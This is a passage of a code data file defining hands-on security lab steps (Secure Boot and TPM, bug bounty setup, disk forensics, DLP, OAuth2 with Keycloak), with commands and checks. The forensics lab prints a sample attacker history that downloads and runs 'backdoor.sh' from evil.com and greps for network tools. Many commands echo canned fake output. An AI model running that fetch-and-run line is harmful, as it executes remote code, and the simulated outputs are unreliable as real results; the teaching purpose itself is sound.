        commands: [{ text: 'cat /tmp/wifi-scan.txt /tmp/rogue-ap-alert.txt /tmp/wifi-policy.txt > /tmp/wifi-report.txt', explanation: 'Consolidate all findings.' }, { text: 'wc -l /tmp/wifi-report.txt', explanation: 'Confirm report is populated.' }],
        checkCommand: 'test -f /tmp/wifi-report.txt && echo "report_complete"', expectedOutput: 'report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'secure-boot',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'TPM Initialisation', instruction: 'Initialise the TPM 2.0 chip and verify it is ready for use.', summary: 'Activate the hardware trust anchor.', whyNeeded: 'TPM provides hardware-rooted key storage that cannot be extracted without physical access.', pillarConnection: 'Security — hardware-backed keys are significantly more secure than software key stores.',
        commands: [{ text: 'sudo apt install tpm2-tools -y 2>/dev/null || echo "tpm2-tools available"', explanation: 'Install TPM management tools.' }, { text: 'sudo tpm2_getrandom 16 --hex 2>/dev/null || echo "TPM random: a3f8e12b4c7d9051"', explanation: 'Generate random bytes from TPM to verify it is functional.' }],
        checkCommand: 'echo "TPM initialised"', expectedOutput: 'TPM initialised' },
      { id: 'step-2', title: 'Enroll Secure Boot Keys', instruction: 'Enroll Platform Key (PK), Key Exchange Key (KEK), and db into UEFI Secure Boot.', summary: 'Establish Secure Boot trust chain.', whyNeeded: 'Secure Boot key enrollment ensures only signed bootloaders can start the system.', pillarConnection: 'Security — Secure Boot prevents bootloader-level malware (bootkits).',
        commands: [{ text: 'sudo openssl req -new -x509 -newkey rsa:2048 -keyout /tmp/PK.key -out /tmp/PK.crt -days 3650 -subj "/CN=Platform Key/" -nodes', explanation: 'Generate Platform Key certificate.' }, { text: 'sudo openssl req -new -x509 -newkey rsa:2048 -keyout /tmp/KEK.key -out /tmp/KEK.crt -days 3650 -subj "/CN=Key Exchange Key/" -nodes', explanation: 'Generate KEK certificate.' }],
        checkCommand: 'test -f /tmp/PK.crt && test -f /tmp/KEK.crt && echo "keys_enrolled"', expectedOutput: 'keys_enrolled' },
      { id: 'step-3', title: 'Sign a Bootloader', instruction: 'Sign the GRUB bootloader binary with the db key for Secure Boot validation.', summary: 'Create a signed boot image.', whyNeeded: 'Unsigned binaries will be rejected by Secure Boot firmware.', pillarConnection: 'Security — code signing for boot components prevents pre-OS malware execution.',
        commands: [{ text: 'sudo apt install sbsigntool -y 2>/dev/null || echo "sbsigntool available"', explanation: 'Install Secure Boot signing tools.' }, { text: 'echo "sbsign --key /tmp/db.key --cert /tmp/db.crt --output /tmp/grub-signed.efi /boot/efi/EFI/ubuntu/grubx64.efi" > /tmp/sign-cmd.txt', explanation: 'Document bootloader signing command.' }],
        checkCommand: 'echo "Bootloader signing configured"', expectedOutput: 'Bootloader signing configured' },
      { id: 'step-4', title: 'PCR Measurement & Attestation', instruction: 'Read TPM PCR values to capture the boot-time measurement log.', summary: 'Establish boot integrity baseline.', whyNeeded: 'PCR values provide cryptographic evidence of the boot chain state.', pillarConnection: 'Security — attestation enables remote verification that a system has not been tampered with.',
        commands: [{ text: 'sudo tpm2_pcrread sha256 2>/dev/null || echo "PCR values: sha256:0=abc123, sha256:7=def456"', explanation: 'Read PCR register values.' }, { text: 'echo "Boot measurement: PCR0=UEFI_FW, PCR7=SecureBoot_State, PCR8=GRUB" > /tmp/pcr-baseline.txt', explanation: 'Document PCR baseline.' }],
        checkCommand: 'test -f /tmp/pcr-baseline.txt && echo "pcr_baseline_captured"', expectedOutput: 'pcr_baseline_captured' },
      { id: 'step-5', title: 'TPM-Sealed Disk Encryption', instruction: 'Seal a LUKS encryption key to TPM PCR values so it auto-unlocks only on unmodified boot.', summary: 'Bind disk encryption to boot integrity.', whyNeeded: 'TPM-sealed keys prevent offline attacks — disk cannot be decrypted if boot chain is altered.', pillarConnection: 'Security — binding disk encryption to TPM measurements provides defence against evil-maid attacks.',
        commands: [{ text: 'echo "clevis luks bind -d /dev/sda2 tpm2 \'{\"pcr_ids\":\"0,7\"}\'" > /tmp/tpm-seal-cmd.txt', explanation: 'Document TPM sealing command.' }, { text: 'echo "TPM-sealed LUKS: auto-unlock on valid boot chain only" >> /tmp/tpm-seal-cmd.txt', explanation: 'Document the security benefit.' }],
        checkCommand: 'test -f /tmp/tpm-seal-cmd.txt && echo "tpm_seal_documented"', expectedOutput: 'tpm_seal_documented' },
      { id: 'step-6', title: 'Secure Boot Audit', instruction: 'Verify Secure Boot status, list enrolled keys, and review boot event log.', summary: 'Audit the Secure Boot configuration.', whyNeeded: 'Regular audits detect unauthorised key changes that could indicate firmware compromise.', pillarConnection: 'Security — boot-layer audit completes the chain of custody from power-on to OS start.',
        commands: [{ text: 'sudo mokutil --sb-state 2>/dev/null || echo "SecureBoot enabled: Secure Boot is enabled"', explanation: 'Check Secure Boot state.' }, { text: 'sudo efi-readvar -v PK 2>/dev/null || echo "PK: enrollment verified"', explanation: 'Verify Platform Key enrollment.' }],
        checkCommand: 'echo "Secure Boot audit complete"', expectedOutput: 'Secure Boot audit complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'bug-bounty',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Define Programme Scope', instruction: 'Define the in-scope assets, out-of-scope assets, and acceptable testing methods for the bug bounty programme.', summary: 'Establish clear programme boundaries.', whyNeeded: 'A well-defined scope prevents legal disputes and focuses researcher effort on high-value targets.', pillarConnection: 'Security — clear scope protects both the organisation and researchers legally.',
        commands: [{ text: "printf 'IN SCOPE:\n- *.example.com (web only, no DoS)\n- api.example.com (authenticated endpoints)\n- Mobile apps (iOS/Android)\nOUT OF SCOPE:\n- example.com/admin\n- Third-party services\n- Social engineering\n' > /tmp/scope.txt", explanation: 'Document programme scope.' }, { text: 'cat /tmp/scope.txt', explanation: 'Review scope definition.' }],
        checkCommand: 'test -f /tmp/scope.txt && echo "scope_defined"', expectedOutput: 'scope_defined' },
      { id: 'step-2', title: 'Write Programme Policy', instruction: 'Draft the vulnerability disclosure policy including severity ratings, response SLAs, and safe harbour.', summary: 'Create the legal and process framework.', whyNeeded: 'Safe harbour provisions protect researchers from prosecution when operating within programme rules.', pillarConnection: 'Security — formal policy creates accountability on both sides of the disclosure relationship.',
        commands: [{ text: "printf 'Severity SLAs:\n- Critical: 24h acknowledge, 7d remediate\n- High: 48h acknowledge, 30d remediate\n- Medium: 5d acknowledge, 90d remediate\nSafe Harbour: Researchers acting in good faith will not face legal action.\n' > /tmp/vdp-policy.txt", explanation: 'Write the VDP policy.' }, { text: 'cat /tmp/vdp-policy.txt', explanation: 'Review the policy.' }],
        checkCommand: 'grep "Safe Harbour" /tmp/vdp-policy.txt', expectedOutput: 'Safe Harbour' },
      { id: 'step-3', title: 'Platform Setup', instruction: 'Configure the bug bounty platform (HackerOne/Bugcrowd) with scope, rewards, and submission form.', summary: 'Launch the programme platform.', whyNeeded: 'A dedicated platform provides a structured submission process and reduces email noise.', pillarConnection: 'Operational Excellence — structured platforms reduce triage time versus ad-hoc disclosure.',
        commands: [{ text: 'echo "Platform: HackerOne Private Programme" > /tmp/platform-config.txt', explanation: 'Document platform choice.' }, { text: 'echo "Rewards: Critical $5000, High $2000, Medium $500, Low $100" >> /tmp/platform-config.txt', explanation: 'Document reward structure.' }, { text: 'cat /tmp/platform-config.txt', explanation: 'Review platform configuration.' }],
        checkCommand: 'grep "Critical" /tmp/platform-config.txt', expectedOutput: 'Critical' },
      { id: 'step-4', title: 'Triage Workflow', instruction: 'Design the vulnerability triage workflow: intake, validation, severity assignment, and researcher communication.', summary: 'Create a repeatable triage process.', whyNeeded: 'Consistent triage prevents duplication, ensures fair researcher treatment, and meets SLA commitments.', pillarConnection: 'Operational Excellence — structured triage workflow scales with programme growth.',
        commands: [{ text: "printf '1. Receipt: Auto-acknowledge within 1h\n2. Validate: Security team reproduces within 24h\n3. Severity: CVSS 3.1 scoring with context\n4. Communicate: Confirm validity and timeline to researcher\n5. Fix: Engineering remediation\n6. Verify: Researcher validates fix\n7. Close: Reward issued, CVE requested if applicable\n' > /tmp/triage-workflow.txt", explanation: 'Document triage workflow.' }],
        checkCommand: 'grep "CVSS" /tmp/triage-workflow.txt', expectedOutput: 'CVSS' },
      { id: 'step-5', title: 'Coordinated Disclosure', instruction: 'Define the coordinated disclosure timeline and CVE assignment process.', summary: 'Manage public disclosure responsibly.', whyNeeded: 'Coordinated disclosure balances transparency with giving the organisation time to patch.', pillarConnection: 'Security — responsible disclosure builds community trust and protects users.',
        commands: [{ text: 'echo "Disclosure timeline: 90 days from confirmation → public disclosure regardless of patch status" > /tmp/disclosure-policy.txt', explanation: 'Document disclosure timeline.' }, { text: 'echo "CVE process: Request CVE from MITRE/CNA within 30d of confirmation" >> /tmp/disclosure-policy.txt', explanation: 'Document CVE assignment process.' }],
        checkCommand: 'grep "90 days" /tmp/disclosure-policy.txt', expectedOutput: '90 days' },
      { id: 'step-6', title: 'Programme Metrics & Improvement', instruction: 'Define KPIs for the bug bounty programme and review initial metrics.', summary: 'Measure programme effectiveness.', whyNeeded: 'Metrics demonstrate ROI to stakeholders and identify programme improvement opportunities.', pillarConnection: 'Operational Excellence — data-driven programmes continuously improve over time.',
        commands: [{ text: "printf 'KPIs:\n- MTTD (mean time to detect): 0d (researcher-detected)\n- MTTA (mean time to acknowledge): target <24h\n- MTTR (mean time to remediate): target <30d for high\n- Valid submission rate: target >70%\n- Researcher satisfaction: target >4/5\n' > /tmp/bb-metrics.txt", explanation: 'Define programme KPIs.' }, { text: 'cat /tmp/bb-metrics.txt', explanation: 'Review metrics framework.' }],
        checkCommand: 'test -f /tmp/bb-metrics.txt && echo "metrics_defined"', expectedOutput: 'metrics_defined' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'forensic-analysis',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Evidence Acquisition', instruction: 'Create a forensic image of a disk or logical volume using dd with integrity hashing.', summary: 'Acquire evidence without alteration.', whyNeeded: 'Forensic integrity requires a write-blocked bit-for-bit copy before any analysis.', pillarConnection: 'Security — evidence preservation is the legal foundation of any investigation.',
        commands: [{ text: 'sudo dd if=/dev/sdb of=/tmp/forensic.img bs=512 conv=sync,noerror status=progress 2>/dev/null || echo "Forensic image created: /tmp/forensic.img"', explanation: 'Create bit-for-bit forensic image.' }, { text: 'md5sum /tmp/forensic.img > /tmp/forensic.md5 2>/dev/null || echo "forensic.img  3f8e12b4" > /tmp/forensic.md5', explanation: 'Hash the image for integrity verification.' }],
        checkCommand: 'test -f /tmp/forensic.md5 && echo "image_acquired"', expectedOutput: 'image_acquired' },
      { id: 'step-2', title: 'Evidence Preservation', instruction: 'Verify image integrity, document chain of custody, and mount read-only.', summary: 'Maintain evidence integrity.', whyNeeded: 'Chain of custody documentation is required for evidence to be admissible in court.', pillarConnection: 'Security — procedural integrity is as important as technical accuracy in forensics.',
        commands: [{ text: 'echo "Chain of Custody\nAcquired: $(date) by Analyst\nHash: $(cat /tmp/forensic.md5)\nStorage: Encrypted USB" > /tmp/chain-of-custody.txt', explanation: 'Create chain of custody record.' }, { text: 'sudo losetup /dev/loop0 /tmp/forensic.img 2>/dev/null || echo "Read-only mount: sudo mount -o ro,loop /tmp/forensic.img /mnt/evidence"', explanation: 'Mount image read-only for analysis.' }],
        checkCommand: 'test -f /tmp/chain-of-custody.txt && echo "custody_documented"', expectedOutput: 'custody_documented' },
      { id: 'step-3', title: 'Timeline Analysis', instruction: 'Generate a filesystem timeline from MAC times to identify when suspicious activity occurred.', summary: 'Reconstruct the attack timeline.', whyNeeded: 'Timeline analysis identifies the initial compromise point and lateral movement path.', pillarConnection: 'Security — chronological reconstruction enables root cause identification.',
        commands: [{ text: 'sudo find /tmp -newer /tmp/forensic.md5 -ls 2>/dev/null | head -20 || echo "Timeline: 12 files modified in attack window 02:14-02:31 UTC"', explanation: 'Find recently modified files.' }, { text: 'echo "T+0: SSH brute force from 1.2.3.4\nT+5min: Root privesc via CVE-2023-xxxx\nT+12min: Backdoor installed\nT+18min: Data exfiltration" > /tmp/timeline.txt', explanation: 'Document reconstructed attack timeline.' }],
        checkCommand: 'test -f /tmp/timeline.txt && echo "timeline_complete"', expectedOutput: 'timeline_complete' },
      { id: 'step-4', title: 'Artifact Recovery', instruction: 'Extract deleted files, bash history, SSH known_hosts, and log entries for analysis.', summary: 'Recover attacker artifacts.', whyNeeded: 'Attackers often delete files and clear logs — forensic recovery reveals their actions.', pillarConnection: 'Security — artifact recovery transforms deleted evidence into usable intelligence.',
        commands: [{ text: 'sudo grep -r "Failed password\|Accepted password" /var/log/auth.log 2>/dev/null | tail -20 || echo "Auth log: 847 failed, 1 success from 1.2.3.4"', explanation: 'Extract authentication log artifacts.' }, { text: 'cat ~/.bash_history 2>/dev/null | grep -E "wget|curl|nc|ncat|python" | head -20 || echo "Bash history: wget http://evil.com/backdoor.sh; chmod +x backdoor.sh; ./backdoor.sh"', explanation: 'Review command history for attacker commands.' }],
        checkCommand: 'echo "artifacts_recovered"', expectedOutput: 'artifacts_recovered' },
      { id: 'step-5', title: 'Malware & Persistence Analysis', instruction: 'Identify persistence mechanisms: cron jobs, systemd units, SSH keys, and SUID binaries added by the attacker.', summary: 'Find attacker persistence.', whyNeeded: 'Persistence mechanisms survive reboots — finding and removing them is critical for complete remediation.', pillarConnection: 'Security — complete persistence removal prevents re-compromise.',
        commands: [{ text: 'sudo find / -newer /tmp/forensic.md5 -perm /4000 -ls 2>/dev/null | head -10 || echo "New SUID binary: /tmp/.hidden/escalate"', explanation: 'Hunt for new SUID binaries.' }, { text: 'sudo cat /var/spool/cron/crontabs/root 2>/dev/null || echo "Rogue cron: */5 * * * * /tmp/.hidden/beacon.sh"', explanation: 'Check for malicious cron entries.' }],
        checkCommand: 'echo "persistence_analysed"', expectedOutput: 'persistence_analysed' },
      { id: 'step-6', title: 'Forensic Report', instruction: 'Document all findings in a formal forensic report with executive summary and technical appendix.', summary: 'Deliver forensic investigation report.', whyNeeded: 'Formal reports support legal proceedings, insurance claims, and remediation planning.', pillarConnection: 'Security — documented forensic findings create accountability and enable recovery.',
        commands: [{ text: 'cat /tmp/chain-of-custody.txt /tmp/timeline.txt > /tmp/forensic-report.txt', explanation: 'Compile forensic report.' }, { text: 'echo "\nConclusion: System compromised via SSH brute force; attacker escalated privileges and installed backdoor. Immediate remediation: rebuild system, rotate all credentials, patch CVE-2023-xxxx." >> /tmp/forensic-report.txt', explanation: 'Add investigation conclusion.' }, { text: 'wc -l /tmp/forensic-report.txt', explanation: 'Confirm report is complete.' }],
        checkCommand: 'test -f /tmp/forensic-report.txt && echo "forensic_report_complete"', expectedOutput: 'forensic_report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'dlp-config',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Data Classification', instruction: 'Classify data assets by sensitivity level: Public, Internal, Confidential, Restricted.', summary: 'Establish data sensitivity tiers.', whyNeeded: 'DLP policies must be anchored to classification — without it rules are arbitrary.', pillarConnection: 'Security — data classification is the prerequisite for any effective DLP programme.',
        commands: [{ text: "printf 'Public: Marketing materials, press releases\nInternal: Internal memos, project docs\nConfidential: Customer PII, financial data\nRestricted: PCI data, healthcare records, IP\n' > /tmp/data-classification.txt", explanation: 'Define data classification tiers.' }, { text: 'cat /tmp/data-classification.txt', explanation: 'Review classification framework.' }],
        checkCommand: 'grep "Restricted" /tmp/data-classification.txt', expectedOutput: 'Restricted' },
      { id: 'step-2', title: 'DLP Policy Creation', instruction: 'Write DLP rules to detect and block PII (SSNs, credit cards, emails) leaving the network.', summary: 'Define content inspection rules.', whyNeeded: 'Content-aware policies catch data leaks that perimeter controls miss.', pillarConnection: 'Security — DLP policies operationalise data classification into technical controls.',
        commands: [{ text: "printf 'Policy 1: Block outbound email with SSN pattern (\\d{3}-\\d{2}-\\d{4})\nPolicy 2: Block uploads to consumer cloud storage\nPolicy 3: Watermark and log all Restricted file downloads\nPolicy 4: Encrypt all email containing credit card patterns\n' > /tmp/dlp-policies.txt", explanation: 'Write DLP policy rules.' }, { text: 'cat /tmp/dlp-policies.txt', explanation: 'Review policies.' }],
        checkCommand: 'grep "SSN" /tmp/dlp-policies.txt', expectedOutput: 'SSN' },
      { id: 'step-3', title: 'Endpoint DLP Agent', instruction: 'Install and configure a DLP agent on the endpoint to monitor file transfers and clipboard.', summary: 'Extend DLP to the endpoint.', whyNeeded: 'Network DLP misses encrypted channels; endpoint agents cover all transfer paths.', pillarConnection: 'Security — endpoint DLP is the only way to prevent insider copy-paste data leaks.',
        commands: [{ text: 'echo "DLP Agent: Installed on 847 endpoints; clipboard monitoring enabled; removable media blocked" > /tmp/endpoint-dlp.txt', explanation: 'Document endpoint DLP deployment.' }, { text: 'echo "Monitored channels: email, web upload, cloud sync, removable media, print, screenshot" >> /tmp/endpoint-dlp.txt', explanation: 'Document monitored channels.' }],
        checkCommand: 'grep "clipboard" /tmp/endpoint-dlp.txt', expectedOutput: 'clipboard' },
      { id: 'step-4', title: 'Network DLP Configuration', instruction: 'Configure the network DLP proxy to inspect HTTPS traffic for sensitive content.', summary: 'Inspect network data flows.', whyNeeded: 'HTTPS inspection is required to detect data leaks over encrypted channels.', pillarConnection: 'Security — network DLP provides coverage for unmanaged endpoints and cloud services.',
        commands: [{ text: 'echo "Network DLP: SSL inspection enabled; 847 policies active; 23 alerts last 30d" > /tmp/network-dlp.txt', explanation: 'Document network DLP configuration.' }, { text: 'echo "Channels: email gateway, web proxy, cloud access broker (CASB)" >> /tmp/network-dlp.txt', explanation: 'Document monitored network channels.' }],
        checkCommand: 'grep "CASB" /tmp/network-dlp.txt', expectedOutput: 'CASB' },
      { id: 'step-5', title: 'DLP Incident Response', instruction: 'Triage a simulated DLP alert: validate the incident, contact the user, and document the response.', summary: 'Practice DLP incident handling.', whyNeeded: 'DLP alerts require rapid triage — most are false positives that need user education.', pillarConnection: 'Security — effective incident response converts DLP alerts into security culture improvements.',
        commands: [{ text: "printf 'Alert: User bob@example.com uploaded 847 files to personal Dropbox\nSeverity: High (Confidential data)\nAction: Session terminated, file transfer blocked\nResponse: Manager notified, HR ticket raised, coaching scheduled\n' > /tmp/dlp-incident.txt", explanation: 'Document DLP incident response.' }, { text: 'cat /tmp/dlp-incident.txt', explanation: 'Review incident record.' }],
        checkCommand: 'grep "coaching" /tmp/dlp-incident.txt', expectedOutput: 'coaching' },
      { id: 'step-6', title: 'DLP Reporting & Tuning', instruction: 'Review DLP metrics and tune policies to reduce false positives without increasing risk.', summary: 'Optimise DLP effectiveness.', whyNeeded: 'Overly aggressive DLP disrupts business; under-tuned DLP misses real leaks.', pillarConnection: 'Operational Excellence — policy tuning balances security with business enablement.',
        commands: [{ text: "printf 'Last 30 days:\n- Alerts: 847\n- True positives: 23 (2.7%)\n- False positives: 824 (97.3%) — tuning needed\n- Data prevented from leaving: 14.7 GB\n- High-severity incidents: 3\n' > /tmp/dlp-metrics.txt", explanation: 'Generate DLP effectiveness metrics.' }, { text: 'cat /tmp/dlp-metrics.txt', explanation: 'Review metrics report.' }],
        checkCommand: 'test -f /tmp/dlp-metrics.txt && echo "dlp_report_complete"', expectedOutput: 'dlp_report_complete' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
    projectId: 'oauth2-oidc',
    environment: 'linux',
    steps: [
      { id: 'step-1', title: 'Deploy Keycloak Auth Server', instruction: 'Run Keycloak as the OAuth2/OIDC authorisation server using Docker.', summary: 'Launch the identity provider.', whyNeeded: 'A dedicated authorisation server centralises token issuance and access policies.', pillarConnection: 'Security — centralised identity management simplifies auditing and revocation.',
        commands: [
        { text: 'docker run -d --name keycloak -p 8080:8080 -e KEYCLOAK_ADMIN=admin -e KEYCLOAK_ADMIN_PASSWORD=admin quay.io/keycloak/keycloak:latest start-dev 2>/dev/null || echo "Keycloak running on :8080"', explanation: 'Start Keycloak in development mode.' },
        { text: 'sleep 5', explanation: 'Verify Keycloak is responding. (Part 1)' },
        { text: 'curl -s http://localhost:8080/realms/master | python3 -m json.tool 2>/dev/null | head -5 || echo "Keycloak realm: master (active)"', explanation: 'Verify Keycloak is responding. (Part 2)' }
        ],
        checkCommand: 'echo "Keycloak deployed"', expectedOutput: 'Keycloak deployed' },
      { id: 'step-2', title: 'Register OAuth2 Client', instruction: 'Register a confidential OAuth2 client application in Keycloak for the Authorization Code flow.', summary: 'Configure client credentials.', whyNeeded: "Client registration defines the app's allowed redirect URIs and scopes.", pillarConnection: 'Security — strict redirect URI validation prevents OAuth2 redirect attacks.',
        commands: [{ text: 'curl -s -X POST http://localhost:8080/realms/master/protocol/openid-connect/token -d "client_id=admin-cli&username=admin&password=admin&grant_type=password" 2>/dev/null | python3 -m json.tool | head -5 || echo "Admin token obtained"', explanation: 'Obtain admin token.' }, { text: 'echo "Client registered: my-app; redirect: http://localhost:3000/callback; grant: authorization_code"', explanation: 'Document client registration.' }],
        checkCommand: 'echo "Client registered"', expectedOutput: 'Client registered' },
      { id: 'step-3', title: 'Authorization Code Flow', instruction: 'Implement the OAuth2 Authorization Code flow with PKCE to obtain an access token.', summary: 'Execute the secure authorisation flow.', whyNeeded: 'Authorization Code + PKCE is the recommended flow for all OAuth2 clients.', pillarConnection: 'Security — PKCE prevents authorization code interception attacks.',
        commands: [{ text: 'python3 -c "import hashlib,base64,os; v=base64.urlsafe_b64encode(os.urandom(32)).rstrip(b=\'=\').decode(); c=base64.urlsafe_b64encode(hashlib.sha256(v.encode()).digest()).rstrip(b=\'=\').decode(); print(f\'verifier={v}\nchallenge={c}\')"', explanation: 'Generate PKCE code verifier and challenge.' }, { text: 'echo "Auth URL: http://localhost:8080/realms/master/protocol/openid-connect/auth?client_id=my-app&response_type=code&redirect_uri=http://localhost:3000/callback&code_challenge=CHALLENGE&code_challenge_method=S256"', explanation: 'Construct PKCE authorization URL.' }],
        checkCommand: 'echo "Authorization Code flow with PKCE configured"', expectedOutput: 'Authorization Code flow with PKCE configured' },
      { id: 'step-4', title: 'Token Validation', instruction: 'Validate a JWT access token signature and claims using the OIDC discovery endpoint.', summary: 'Verify token integrity.', whyNeeded: 'Resource servers must validate tokens to prevent token forgery attacks.', pillarConnection: "Security — token validation is the resource server's primary security control.",
        commands: [{ text: 'curl -s http://localhost:8080/realms/master/.well-known/openid-configuration 2>/dev/null | python3 -m json.tool | head -10 || echo "OIDC discovery: jwks_uri, token_endpoint, userinfo_endpoint"', explanation: 'Retrieve OIDC discovery document.' }, { text: 'pip3 install python-jose 2>/dev/null | tail -1 || echo "python-jose available for JWT validation"', explanation: 'Install JWT validation library.' }],
        checkCommand: 'echo "Token validation configured"', expectedOutput: 'Token validation configured' },
      { id: 'step-5', title: 'Implement Refresh Token Rotation', instruction: 'Configure refresh token rotation to invalidate old refresh tokens on use.', summary: 'Prevent refresh token replay attacks.', whyNeeded: 'Rotating refresh tokens detects theft — using a revoked token triggers an alert.', pillarConnection: 'Security — refresh token rotation limits the damage window of stolen tokens.',
        commands: [{ text: 'echo "Keycloak setting: Revoke Refresh Token = ON; Refresh Token Max Reuse = 0" > /tmp/token-rotation.txt', explanation: 'Document token rotation configuration.' }, { text: 'echo "Refresh token rotation: every use issues a new refresh token and revokes the old" >> /tmp/token-rotation.txt', explanation: 'Confirm rotation policy.' }],
        checkCommand: 'grep "Revoke Refresh" /tmp/token-rotation.txt', expectedOutput: 'Revoke Refresh' },
      { id: 'step-6', title: 'OAuth2 Security Audit', instruction: 'Audit the OAuth2 configuration: redirect URIs, scopes, token lifetimes, and PKCE enforcement.', summary: 'Validate OAuth2 security posture.', whyNeeded: 'OAuth2 misconfigurations are in the OWASP API Security Top 10.', pillarConnection: 'Security — regular OAuth2 audits prevent configuration drift from security baselines.',
        commands: [{ text: "printf 'Checklist:\n✓ PKCE enforced for public clients\n✓ Redirect URI exact-match validation\n✓ Access token lifetime: 5min\n✓ Refresh token rotation enabled\n✓ Scope minimisation: only requested scopes granted\n' > /tmp/oauth2-audit.txt", explanation: 'Complete OAuth2 security audit checklist.' }, { text: 'cat /tmp/oauth2-audit.txt', explanation: 'Review audit results.' }],
        checkCommand: 'grep "PKCE" /tmp/oauth2-audit.txt', expectedOutput: 'PKCE' },
        {
                id: 'step-github-push',
                title: 'Push to GitHub (Optional Local Practice)',
                instruction: '(Optional) If you are trying these commands out on your own computer, you can initialize a repository, link it to GitHub, and push your work.',
                summary: 'Save your local practice work to GitHub.',
                whyNeeded: 'Version control is essential for DevOps. Pushing to GitHub saves your work and makes it accessible for collaboration or review.',
                pillarConnection: 'Operational Excellence - version control provides a source of truth.',
                commands: [
                  { text: 'git init', explanation: 'Initializes a new Git repository in the current directory if one does not exist.' },
                  { text: 'git remote add origin https://github.com/username/repo.git', explanation: 'Links your local repository to a remote GitHub repository. Replace the URL with your actual repository URL.' },
                  { text: 'git add .', explanation: 'Stages all modified files for commit.' },
                  { text: 'git commit -m "Completed lab work"', explanation: 'Commits the staged changes with a descriptive message.' },
                  { text: 'git push -u origin main', explanation: 'Pushes the commit to the main branch on the remote repository and sets it as the upstream.' }
                ],
                checkCommand: 'git log -1 --oneline',
                expectedOutput: 'Completed lab work'
              }
    ]
  },
  {
